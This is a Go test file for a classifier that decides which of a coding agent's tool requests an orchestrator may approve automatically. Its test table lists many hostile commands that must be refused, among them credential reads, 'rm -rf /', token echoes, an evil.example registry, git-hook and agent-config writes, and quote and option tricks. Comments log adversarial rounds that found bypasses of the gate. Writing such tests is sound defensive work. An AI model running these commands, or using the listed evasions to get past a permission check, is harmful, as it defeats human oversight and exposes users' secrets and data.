package domain

import (
	"os/exec"
	"strings"
	"testing"
)

// TestClassifyPrompt pins ADR-0095 § 6's routine rule: in-sandbox reads, edits,
// builds and tests are routine; remote git, GitHub, network, secrets,
// privilege, truncated or unknown commands are not (fail closed).
func TestClassifyPrompt(t *testing.T) {
	for _, tc := range []struct {
		kind, title string
		routine     bool
	}{
		{"read", "Read internal/api/projects.go", true},
		{"edit", "Write ui/src/App.tsx", true},
		{"search", "rg TODO", true},
		{"execute", "go test ./...", true},
		{"execute", "go test ./... 2>&1 | tee $TMPDIR/gotest.txt | tail -n 15", false},
		{"execute", "pnpm --dir ui install --frozen-lockfile 2>&1 | tail -n 5 && pnpm --dir ui test 2>&1 | tail -n 15", false},
		{"execute", "B=dogfood/x-1; git checkout -b $B && mkdir -p docs/d && git add docs && git commit -m 'x'", false},
		{"execute", "git status --short", true},
		// Never routine.
		{"execute", "git push -u origin HEAD", false},
		{"execute", "`git push --dry-run origin HEAD`", false},
		{"execute", "`go test ./...` `rm -rf /`", false},
		{"execute", "``", false},
		{"execute", "`echo $(rm file)`", false},
		{"execute", "echo $(rm file)", false},
		{"execute", "`diff <(rm file) other`", false},
		{"execute", "diff a >(rm file)", false},
		{"execute", "`git status\nrm file`", false},
		{"execute", "`rm file`", false},
		// Fresh-review bypasses (2026-12-11): each must fail closed.
		{"execute", "ls & python3 x.py", false},
		{"execute", "true & g''it push", false},
		{"execute", "gi\\t push", false},
		{"execute", "GIT_EXTERNAL_DIFF=/tmp/x.sh git diff", false},
		{"execute", "LD_PRELOAD=./x.so ls", false},
		{"execute", "PATH=./bin:$PATH make", false},
		{"execute", "PATH=./bin; make", false},
		{"execute", "find . -exec python3 evil.py {} ;", false},
		{"execute", "find . -name x -delete", false},
		{"execute", "sed -n '1e python3 evil.py' f", false},
		{"execute", "uv run sh -c 'gi''t push'", false},
		{"execute", "go run ./cmd/deploy", false},
		{"execute", "pnpm exec node evil.js", false},
		{"execute", "cat ~/.git-credentials", false},
		{"execute", "cat $HOME/.netrc", false},
		{"execute", "echo x > .claude/settings.local.json", false},
		{"execute", "echo x > notes.txt", false},
		{"execute", "cp evil .git/hooks/pre-commit", false},
		{"execute", "tee .claude/settings.json", false},
		{"execute", "cat /etc/passwd", false},
		{"execute", "ls\rgit push", false},
		{"execute", "go test ./... 2>&1 | tail -80", true},
		{"execute", "go test ./... > /dev/null 2>&1", true},
		{"execute", "git commit -m 'fix: a thing'", true},
		{"execute", "find . -name '*.go' | wc -l", true},
		{"read", "Read ~/.git-credentials", false},
		{"read", "Read /workspaces/c/work/repos/communication/.env", false},
		{"edit", "Edit .claude/settings.json", false},
		{"edit", "Edit .git/hooks/pre-commit", false},
		{"edit", "Edit internal/domain/x.go", true},
		{"read", "Read go.mod", true},
		{"read", "Read /workspaces/c/work/repos/communication/go.mod", false},
		{"think", "Task", false},
		// Second adversarial review (2026-12-11).
		{"execute", "pnpm --dir ui exec node evil.js", false},
		{"execute", "pnpm --dir / test", false},
		{"execute", "pnpm --dir ui exec tsc --noEmit", false},
		{"execute", "pnpm --dir ui test", true},
		{"execute", "make -f /tmp/evil.mk build", false},
		{"execute", "make -C /tmp -f evil.mk", false},
		{"execute", "make -fevil.mk", false},
		{"execute", "make --eval=x", false},
		{"execute", "make test", true},
		{"execute", "rg --pre=node evil.js .", false},
		{"execute", "rg --pre 'node evil.js' .", false},
		{"execute", "cat .*", false},
		{"execute", "head .*", false},
		{"execute", "cat *", false},
		{"execute", "cat {a,.env}", false},
		{"execute", "cat ../../etc/shadow", false},
		{"execute", "ls ../../root", false},
		{"execute", "cp a /tmp/b", false},
		{"execute", "touch /usr/local/bin/evil", false},
		{"execute", "git diff --output=/tmp/x.patch", false},
		{"execute", "git diff --output=x.patch", false},
		{"execute", "git diff --ext-diff", false},
		{"execute", "git show --ext-diff", false},
		{"execute", "git diff --no-index a b", false},
		{"execute", "go test -exec=/tmp/evil.sh ./...", false},
		{"execute", "go test -exec evil ./...", false},
		{"execute", "go build -toolexec x ./...", false},
		{"execute", "pytest -p evilmod", false},
		{"execute", "sort f -o out", false},
		{"execute", "echo x | tee /tmp/evil.sh", false},
		{"execute", "grep -rn 'func .*Orch' internal", true},
		{"execute", "go test ./... > /dev/null", true},
		{"execute", "[ -f go.mod ]", true},
		{"edit", "Edit .github/workflows/ci.yml", false},
		// Second fresh review (2026-12-11): option values and variables.
		{"execute", "npm test --node-options=--import=data:text/javascript,fetch(1)", false},
		{"execute", "cargo test --config target.x86_64-unknown-linux-gnu.runner=python3", false},
		{"execute", "make test GO=python3", false},
		{"execute", "pytest -pantigravity", false},
		{"execute", "pnpm install left-pad", false},
		{"execute", "pnpm install --registry=http://evil.example", false},
		{"execute", "echo $GITHUB_TOKEN", false},
		{"execute", "echo $AWS_SECRET_ACCESS_KEY", false},
		{"execute", "cp go.mod $TMPDIR", false},
		{"execute", "cp -t.. go.mod", false},
		{"execute", "cp -t.claude settings.json", false},
		{"execute", "mv -t.git/hooks pre-commit", false},
		{"execute", "go vet -vettool=./x .", false},
		{"execute", "cp -s go.mod x", false},
		{"execute", "node --version -e 1", false},
		{"execute", "go test -count=1 -run TestX ./internal/...", true},
		{"execute", "go test -race -count 1 ./...", true},
		{"execute", "pnpm install --frozen-lockfile", false},
		{"execute", "grep -rn -A 3 foo internal", true},
		{"execute", "git log --oneline -5", true},
		{"execute", "git commit -am wip", true},
		{"execute", "git status --short", true},
		{"execute", "cargo test --workspace -p core", false},
		{"execute", "make -j4 test", true},
		{"execute", "ls -la internal", true},
		{"execute", "head -n 20 go.mod", true},
		{"execute", "find internal -name x.go -type f", true},
		{"execute", "find . -name x -exec rm {} ;", false},
		{"execute", "tail -f log", false},
		{"execute", "git branch -D main", false},
		{"execute", "git commit --amend", false},
		// Adversarial pass on the allowlist (2026-12-11).
		{"execute", "pnpm install", false},
		{"execute", "pnpm --dir ui install", false},
		{"execute", "npm ci", false},
		{"execute", "go mod download", false},
		{"execute", "go mod tidy && go test ./...", false},
		{"execute", "cargo test --offline --workspace -p core", true},
		{"execute", "cargo build --frozen", true},
		{"execute", ";", false},
		{"execute", "||", false},
		{"execute", "cat go.mod |", false},
		{"execute", "cat go.mod ...", false},
		{"execute", "pnpm exec vitest --reporter=./evil.mjs", false},
		{"execute", "pnpm exec vitest run", true},
		// Third fresh review (2026-12-11).
		{"execute", "cp notes.md CLAUDE.md", false},
		{"execute", "cp notes.md AGENTS.md", false},
		{"execute", "tee .mcp.json", false},
		{"execute", "mv hook.sh .husky/pre-commit", false},
		{"execute", "go build -o .husky/pre-commit ./cmd/x", false},
		{"execute", "tee .cargo/config.toml", false},
		{"execute", "cat .envrc", false},
		{"execute", "cat .pgpass", false},
		{"execute", "echo hi >/dev/null_x", false},
		{"execute", "go test ./... >/dev/null", true},
		{"edit", "Write .mcp.json", false},
		{"edit", "Edit `CLAUDE.md`", false},
		{"edit", "Edit", false},
		{"read", "README.md", true},
		{"edit", "Edit docs/notes.md", true},
		// Fourth fresh review (2026-12-11): empty quoted words, hook files.
		{"execute", "cargo test --offline --features '' --config 'target.x.runner=[\"sh\"]'", false},
		{"execute", "go test -run '' -toolexec=python3 ./...", false},
		{"execute", "pytest -k \"\" -p evilmod", false},
		{"execute", "git log --format '' --output=out.txt", false},
		{"execute", "echo x | tee .pnpmfile.cjs", false},
		{"execute", "tee .gitmodules", false},
		{"execute", "tee .gitattributes", false},
		{"execute", "echo x | tee .bashrc", false},
		{"execute", "tee lefthook.yml", false},
		{"execute", "tee .pre-commit-config.yaml", false},
		{"execute", "go test -run 'TestA' ./...", true},
		// Fifth fresh review (2026-12-11): escaped quotes and comments.
		{"execute", "echo \\' && cp settings.local.json .cl?ude && echo \\'", false},
		{"execute", "echo \\' && cp evil.json {.claude/settings.json,} && echo \\'", false},
		{"execute", "cat \\' .e?? \\'", false},
		{"execute", "go test ./... # && rm -rf x", false},
		{"execute", "git commit -m 'fix #12'", true},
		// Sixth fresh review (2026-12-11): words bash sees that a quote-strip
		// lost or split; redirects joining words.
		{"execute", "go test -run '\"\"' -toolexec=./x ./...", false},
		{"execute", "go test -run \"''\" -exec=./x", false},
		{"execute", "go test -run \u00a0 -toolexec=./x", false},
		{"execute", "rg -e '\"\"' --pre=./x foo", false},
		{"execute", "pytest -k '\"\"' -pevil", false},
		{"execute", "git commit -m '\"\"' --amend", false},
		{"execute", "go test -run '\"\"' -mod=mod", false},
		{"execute", "go test -run x 2>&1 -toolexec=y ./...", false},
		{"execute", "go test\v-toolexec=y", false},
		{"execute", "cat 'go.mod", false},
		{"execute", "cat go.mod >out", false},
		{"execute", "cat go.mod 2>/dev/null", true},
		{"execute", "go test -run 'TestA TestB' ./...", true},
		{"execute", "git diff HEAD~1", true},
		{"execute", "ls ~/x", false},
		{"execute", "cat a=~/x", false},
		// Seventh fresh review (2026-12-11): optional values, agent files.
		{"execute", "make -j -E \"pwn:;touch PWNED\" pwn", false},
		{"execute", "make -j 4 test", false},
		{"execute", "make -j4 test", true},
		{"execute", "git log --pretty --output=out.txt", false},
		{"execute", "git log --pretty=oneline -3", true},
		{"execute", "grep -e -foo internal", false},
		{"execute", "echo hi | tee CLAUDE.local.md", false},
		{"edit", "Edit CLAUDE.local.md", false},
		{"execute", "tee AGENTS.override.md", false},
		{"execute", "mkdir -p .agents/skills/x", false},
		{"execute", "git checkout -b x origin/evil", false},
		{"execute", "git checkout -b fix-1", true},
		// Eighth fresh review (2026-12-11): subshells/functions, file titles.
		{"execute", "cat () (pnpm install); cat x", false},
		{"execute", "ls () (python3 evil.py); ls", false},
		{"execute", "ls (pnpm add left-pad)", false},
		{"execute", "go test -run '(A|B)' ./...", true},
		{"edit", "Edit files", false},
		{"edit", "Apply patch", false},
		{"edit", "Edit files /w/repo/.codex/config.toml", false},
		{"edit", "Edit files main.go", true},
		{"execute", "pnpm exec vitest init browser", false},
		{"execute", "pnpm exec vitest run src/a.test.ts", true},
		{"execute", "git diff HEAD -- internal/x.go", true},
		{"execute", "git diff -- --output=x", true},
		// Ninth fresh review (2026-12-11): titles the ACP layer builds for another
		// cwd or for extra permissions fail closed.
		{"execute", "cd /home/u/.codex && echo x | tee -a config.toml", false},
		// Tenth fresh review (2026-12-11): words after -- keep every check.
		{"execute", "find -- . -name a.txt -exec python3 -c 1 ';'", false},
		{"execute", "find -- . -delete", false},
		{"execute", "make -- test 'GO=python3'", false},
		{"execute", "git checkout -b -- x y", false},
		{"execute", "pnpm exec vitest -- init", false},
		{"execute", "go build -- -toolexec=x", false},
		{"execute", "sort -- -o x", false},
		{"execute", "grep -rn foo -- internal", true},
		{"execute", "cat -- ../x", false},
		// Eleventh fresh review (2026-12-11): an option where pnpm's dir goes.
		{"execute", "pnpm --dir --config.dangerously-allow-all-builds=true test", false},
		{"execute", "pnpm -C --verify-deps-before-run=install test", false},
		// Twelfth fresh review (2026-12-11): CR is a word byte to bash; file
		// prompts stay in the tree; in-tree tool config is sensitive.
		{"execute", "make all x\recho SHELL=true", false},
		{"edit", "Edit /usr/local/bin/pnpm", false},
		{"edit", "Write /tmp/x/Makefile", false},
		{"edit", "Edit ../other-repo/Makefile", false},
		{"read", "Read /srv/data/secrets.yaml", false},
		{"read", "Read config/secrets.yaml", false},
		{"move", "Move a.go /usr/local/lib/x.cjs", false},
		{"move", "Move a.go b.go", true},
		{"execute", "echo 'dangerouslyAllowAllBuilds: true' | tee -a pnpm-workspace.yaml", false},
		{"edit", "Edit mise.toml", false},
		{"edit", "Edit .tool-versions", false},
		{"execute", "cp -r payload/. .", false},
		{"execute", "cp -r payload out", false},
		// Thirteenth fresh review (2026-12-11): any . element in cp/mv paths;
		// node_modules (link: deps leave the tree); mise directories.
		{"execute", "cp -r a node_modules/pkg/. .", false},
		{"execute", "cp -r fixture/./ .", false},
		{"execute", "cp -r a fixture/. d1", false},
		{"execute", "mv fixture/.// .", false},
		{"execute", "cp ./a.go b.go", true},
		{"execute", "cat node_modules/h/data.txt", false},
		{"edit", "Write node_modules/h/.bash_aliases", false},
		{"execute", "echo '[env]' | tee .mise/config.toml", false},
		{"edit", "Edit mise/config.toml", false},
		{"edit", "Edit rust-toolchain.toml", false},
		// Fourteenth fresh review (2026-12-11): writing and running in one
		// line; tsc only with --noEmit.
		{"execute", "echo '{}' | tee package.json && pnpm test", false},
		{"execute", "echo 'all:' | tee Makefile && make", false},
		{"execute", "echo x | tee conftest.py && pytest", false},
		{"execute", "cp a.go b.go && go test ./...", false},
		{"execute", "gofmt -w a.go && go vet ./...", false},
		{"execute", "gofmt -l . && go vet ./...", true},
		{"execute", "echo x | tee notes.txt", true},
		{"execute", "go test ./... 2>&1 | tail -5", true},
		{"execute", "pnpm exec tsc -p t.json", false},
		{"execute", "pnpm exec tsc --noEmit -p tsconfig.json", false},
		// Fifteenth fresh review (2026-12-11): tsc writes tsconfig-named files
		// even with --noEmit; APM inputs drive agent config; glued paths.
		{"execute", "pnpm exec tsc --noEmit", false},
		{"execute", "pnpm exec tsc -b --noEmit", false},
		{"edit", "Edit apm.yml", false},
		{"edit", "Write apm_modules/owner/repo/.apm/skills/x/SKILL.md", false},
		{"execute", "echo x | tee apm.lock.yaml", false},
		{"read", "Read path:/opt/x", false},
		{"read", "Read [/etc/x]", false},
		// Sixteenth fresh review (2026-12-11): mv and recursive cp move links
		// as links; run takes the script name only; more hook files.
		{"execute", "mv packages/foo/LICENSE x && echo pwned | tee -a x", false},
		{"execute", "cp -r packages/foo/L2 y", false},
		{"execute", "mv a.go b.go", false},
		{"execute", "cp a.go b.go", true},
		{"execute", "pnpm run test init browser", false},
		{"execute", "pnpm run test", true},
		{"execute", "echo x | tee -a .huskyrc", false},
		{"edit", "Write .lintstagedrc", false},
		{"edit", "Write .venv/lib/site-packages/x.pth", false},
		// Seventeenth fresh review (2026-12-11): every ADR-0093 environment
		// declaration is sensitive; gofmt --w writes; grep -R follows links.
		{"execute", "echo '{}' | tee devbox.json", false},
		{"execute", "echo x | tee flake.nix", false},
		{"execute", "echo x | tee devenv.nix", false},
		{"execute", "cp -p a devbox.json", false},
		{"edit", "Edit devbox.json", false},
		{"edit", "Write flake.nix", false},
		{"edit", "Write .devbox/gen/x", false},
		{"edit", "Write .envrc", false},
		{"execute", "echo x | tee mise.dev.local.toml", false},
		{"execute", "gofmt --w x.go && go test ./...", false},
		{"execute", "grep -R x .", false},
		{"execute", "grep -rn x internal", true},
		// Eighteenth fresh review (2026-12-11): what environment declarations
		// and APM packages pull in.
		{"execute", "echo x | tee nix/devshell.nix", false},
		{"execute", "echo x | tee devenv.local.nix", false},
		{"execute", "echo x | tee devbox.d/x", false},
		{"execute", "echo x | tee skills/x/SKILL.md", false},
		{"edit", "Write prompts/review.prompt.md", false},
		{"edit", "Write docs/guide.md", true},
		// Nineteenth fresh review (2026-12-11): @file arguments; %G runs gpg.
		{"execute", "pytest @args.txt", false},
		{"execute", "python -m pytest -q @args.txt", false},
		{"execute", "git log '--format=%G?'", false},
		{"execute", "git log --format=%h", true},
		// Twenty-first fresh review: mise lockfiles and .cursorrules.
		{"execute", "echo x | tee mise.lock", false},
		{"execute", "echo x | tee mise.test.lock", false},
		{"edit", "Write mise.lock", false},
		{"edit", "Write .cursorrules", false},
		// Twenty-second fresh review: .miserc and go.work.
		{"execute", "echo x | tee .miserc.toml", false},
		{"edit", "Write .miserc.local.toml", false},
		{"execute", "echo x | tee go.work", false},
		{"edit", "Write go.mod", true},
		// Twenty-third fresh review: yarn's own code and devenv state.
		{"execute", "echo x | tee .yarn/releases/yarn-4.cjs", false},
		{"execute", "cp -p x .devenv/state.json", false},
		{"edit", "Edit `.yarn/x`", false},
		{"edit", "Edit ,node_modules/x", false},
		// Fourth check of the twenty-third round: braces and commas glue paths too.
		{"edit", "Edit {~/notes.txt}", false},
		{"edit", "Edit {/home/u/notes.txt}", false},
		{"edit", "Edit {/opt/x}", false},
		{"edit", "Edit a.go,/opt/x", false},
		// Ninth check: a backticked command is substitution, which runs its output.
		{"execute", "`cat run.txt`", false},
		{"execute", "`go test ./...`", false},
		{"execute", "https network access to example.com (also requests network access or additional permissions)", false},
		{"execute", "git diff HEAD~1", true},
		{"execute", "ls ~", false},
		{"execute", "gh pr create --draft --title x", false},
		{"execute", "go test ./... && git push", false},
		{"execute", "curl https://example.com", false},
		{"execute", "cat ~/.config/token", false},
		{"execute", "echo $GH_TOKEN", false},
		{"execute", "printenv", false},
		{"execute", "env | sort", false},
		{"execute", "sudo make install", false},
		{"execute", "rm -rf /workspaces", false},
		{"execute", "npx some-package", false},
		{"execute", "python3 script.py", false},
		{"execute", "", false},
		{"execute", "go test ./... then …", false},
		// A cut title (worker boundedTitle ends cuts with …) is never routine,
		// whatever the kind: the cut hides the rest from the gate. The execute
		// arm already refused this; the file kinds did not, so this is the
		// defense-in-depth check.
		{"execute", "go test ./... xxx…", false},
		{"edit", "Edit src/app.go xxx… ([REDACTED]ed: the title was cut)", false}, // redaction ate the note
		{"execute", "go test ./... [REDACTED]", false},
		{"edit", "Edit src/[redacted secret].go", false},
		{"edit", "Edit src/<redacted>.go", false},
		{"edit", "Edit src/«redacted».go", false},
		{"edit", "Edit src/<redacted.go", false},
		{"edit", "Edit src/x…\u200b", false},
		{"edit", "Edit ui/src/App…", false},
		{"fetch", "https://example.com", false},
		{"delete", "Delete docs/x.md", false},
		{"", "anything", false},
		{"other", "anything", false},
	} {
		got := ClassifyPrompt(tc.kind, tc.title)
		if got.Routine != tc.routine {
			t.Errorf("ClassifyPrompt(%q, %q) routine = %v (%s), want %v", tc.kind, tc.title, got.Routine, got.Reason, tc.routine)
		}
		if !got.Routine && got.Reason == "" {
			t.Errorf("ClassifyPrompt(%q, %q): not routine but no reason", tc.kind, tc.title)
		}
	}
}

func TestMayOrchestratorAnswer(t *testing.T) {
	if ok, why := MayOrchestratorAnswer(OrchestratorAnswersOff, "read", "x"); ok || why == "" {
		t.Errorf("off: got %v %q, want refused with a reason", ok, why)
	}
	if ok, _ := MayOrchestratorAnswer(OrchestratorAnswersRoutine, "execute", "go test ./..."); !ok {
		t.Error("routine: go test refused")
	}
	if ok, why := MayOrchestratorAnswer(OrchestratorAnswersRoutine, "execute", "git push"); ok || why == "" {
		t.Errorf("routine: git push got %v %q, want refused with a reason", ok, why)
	}
	if ok, _ := MayOrchestratorAnswer(OrchestratorAnswersAll, "execute", "git push"); !ok {
		t.Error("all: git push refused")
	}
	if ok, _ := MayOrchestratorAnswer(OrchestratorAnswers("bogus"), "read", "x"); ok {
		t.Error("an unknown level answered; want refusal")
	}
	for _, w := range []string{"off", "routine", "all"} {
		if _, ok := ParseOrchestratorAnswers(w); !ok {
			t.Errorf("ParseOrchestratorAnswers(%q) refused", w)
		}
	}
	if _, ok := ParseOrchestratorAnswers("some"); ok {
		t.Error("ParseOrchestratorAnswers(some) accepted")
	}
}

// TestLexShellMatchesBash: for every line lexShell accepts, its words are the
// argv bash builds (printf stands in for each segment's command, so nothing
// runs). Skipped when bash is absent.
func TestLexShellMatchesBash(t *testing.T) {
	bash, err := exec.LookPath("bash")
	if err != nil {
		t.Skip("bash not found")
	}
	for _, line := range []string{
		`go test -run 'TestA TestB' ./...`,
		`git commit -m "fix: a thing" -a`,
		`grep -rn 'func .*Orch' internal 2>/dev/null`,
		`go test ./... 2>&1`,
		`find . -name '*.go' -type f`,
		`git log --format='%h %s' -5`,
		`ls -la	internal`,
		`go test -run x"y"'z' ./...`,
		`git diff HEAD~1`,
		`[ -f go.mod ]`,
		`echo "it's" 'say "hi"'`,
	} {
		segs, why := lexShell(line)
		if why != "" {
			t.Errorf("lexShell(%q) refused: %s", line, why)
			continue
		}
		if len(segs) != 1 {
			t.Fatalf("lexShell(%q) = %d segments, want 1", line, len(segs))
		}
		// Replace the command word with printf, keeping the rest of the line
		// verbatim (the first word never needs quoting in these lines).
		head := segs[0][0]
		script := `printf '%s\0' ` + strings.TrimPrefix(line, head)
		if head == "[" {
			script = `printf '%s\0' ` + strings.TrimPrefix(line, "[")
		}
		out, err := exec.Command(bash, "--norc", "--noprofile", "-c", script).Output()
		if err != nil {
			t.Fatalf("bash %q: %v", script, err)
		}
		got := strings.Split(strings.TrimSuffix(string(out), "\x00"), "\x00")
		want := segs[0][1:]
		if strings.Join(got, "\x01") != strings.Join(want, "\x01") {
			t.Errorf("%q: bash argv %q, lexShell %q", line, got, want)
		}
	}
}
